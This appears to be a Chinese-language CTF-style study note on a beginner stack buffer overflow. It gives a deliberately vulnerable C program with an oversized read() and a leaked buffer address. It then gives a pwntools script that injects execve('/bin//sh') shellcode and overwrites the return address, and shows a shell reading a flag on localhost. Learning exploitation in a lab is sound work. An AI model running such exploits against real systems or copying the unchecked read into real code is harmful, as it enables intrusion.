# c代码

```
#include <stdio.h>
#include <unistd.h>

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);

    char buf[64];

    puts("=== Pwn 101 ===");
    printf("[+] your buffer is @ %p\n", buf);
    printf("[+] shellcode > ");

    read(STDIN_FILENO, buf, 0x200);  

    puts("[+] bye~");
    return 0;
}
```

# python读取buf

```
from pwn import *

r = remote('localhost', 9999)
print(r.recvuntil(b'buffer is @ '))
```

读取到提示词，接下来继续

```
buf = int(r.recvline().strip(), 16)
log.success(f'buf = {hex(buf)}')
```

下一个是buf，

recvline从当前读指针位置开始，读到下一个 \n 为止

```
❯ rye run python app/a.py
[x] Opening connection to localhost on port 9999
[x] Opening connection to localhost on port 9999: Trying ::1
[+] Opening connection to localhost on port 9999: Done
b'=== Pwn 101 ===\n[+] your buffer is @ '
[+] buf = 0x7ffceacebb60
[*] Closed connection to localhost port 9999
```

# 构造sh

因为没有system("bin/sh，需要字节构造")

```
sc = bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05')
log.info(f'shellcode 长度 = {len(sc)}')
```

# 构造payload

ljust 是 Python 字符串/字节的方法：把内容左对齐，右边用指定字符填充到指定长度

```
payload = sc.ljust(72, b'\x90') + p64(buf)
```

72=64+8

main 的 ret → 跳到 buf 开头 → 执行 shellcode → 弹 shell 

# 最后的结果

```
from pwn import *
context.arch = 'amd64'

r = remote('localhost', 9999)
print(r.recvuntil(b'buffer is @ '))
buf = int(r.recvline().strip(), 16)
log.success(f'buf = {hex(buf)}')
sc = bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05')
log.info(f'shellcode 长度 = {len(sc)}')
payload = sc.ljust(72, b'\x90') + p64(buf)
r.sendline(payload)
r.interactive()  
```

```
❯ rye run python app/a.py
[x] Opening connection to localhost on port 9999
[x] Opening connection to localhost on port 9999: Trying ::1
[+] Opening connection to localhost on port 9999: Done
b'=== Pwn 101 ===\n[+] your buffer is @ '
[+] buf = 0x7ffc12f14d80
[*] shellcode 长度 = 23
[*] Switching to interactive mode
[+] shellcode > [+] bye~
cat flag.txt
flag{123}
```





